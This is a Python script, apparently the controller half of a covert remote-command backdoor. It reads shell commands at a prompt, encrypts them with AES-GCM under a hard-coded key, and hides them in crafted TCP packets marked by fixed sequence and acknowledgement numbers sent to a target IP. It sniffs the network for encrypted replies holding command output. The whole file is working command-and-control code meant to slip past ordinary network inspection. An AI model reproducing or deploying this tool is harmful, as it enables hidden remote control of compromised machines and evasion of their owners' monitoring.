# Evelyn Gerber <rgg5169@rit.edu>

from scapy.all import *
import threading
import sys
from time import sleep

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

SECRET_KEY = b'38bbbb78a3c265fb8e1215bebeff1121'  # Change this in production!
aesgcm = AESGCM(SECRET_KEY)
NONCE_SIZE = 12

# Gets list of interfaces with active ip
def get_active_interfaces():
    active_interfaces = []

    for iface in get_if_list():
        ip = get_if_addr(iface)
        if ip and ip != '0.0.0.0':
            active_interfaces.append(iface)

    return active_interfaces

# Encrypts message
def encrypt_message(message):
    nonce = os.urandom(NONCE_SIZE)
    encrypted = aesgcm.encrypt(nonce, message.encode(), None)
    return nonce + encrypted

# Decrypts message
# this is AES GCM so it's authenticated as well
def decrypt_message(encrypted_data):
    if len(encrypted_data) < NONCE_SIZE:
        raise ValueError("Message too short")

    nonce = encrypted_data[:NONCE_SIZE]
    ciphertext = encrypted_data[NONCE_SIZE:]

    try:
        decrypted = aesgcm.decrypt(nonce, ciphertext, None)
        return decrypted.decode()
    except:
        raise ValueError("Authentication failed")


def packet_handler(packet, ips):
    # Fixed seq and ack just reduce number of packets we have to parse
    if IP in packet and packet[IP].dst in ips and TCP in packet and packet[TCP].seq == 67 and packet[TCP].ack == 67 and Raw in packet:
        try:
            msg = decrypt_message(packet[Raw].load) # decrypt message - command after being run
            print(msg)
        except:
            pass

def start_sniffing(ips):
    # Listen on all interfaces for tcp packets
    sniff(filter="tcp", prn=lambda packet: packet_handler(packet, ips), store=0, iface=get_active_interfaces())


def send_command(payload):
    ip = IP(dst=sys.argv[1]) # Get the ip as the first argument to the program
    tcp = TCP(dport=random.randint(1, 2**16-1), sport=random.randint(1, 2**16-1), seq=67, ack=67) # Ports don't matter - set them to whatever
    packet = ip/tcp/encrypt_message(payload) # Craft the packet with an encrypted payload
    send(packet, verbose=0)

def main():
    if len(sys.argv) != 2:
        print('Usage sender.py [target ip]')
        exit(1)

    # get ips so that we only parse packets that are ours
    ips = []
    for iface in get_if_list():
        ip = get_if_addr(iface)
        if ip != '0.0.0.0':
            ips.append(ip)


    thread = threading.Thread(target=lambda: start_sniffing(ips), daemon=True) # Listen and process in the background
    thread.start()

    # Get user input forever
    while True:
        cmd = input('$ ')
        if cmd.strip() == 'exit':
            exit(0)
        send_command(cmd)
        sleep(.5)


if __name__ == '__main__':
    main()
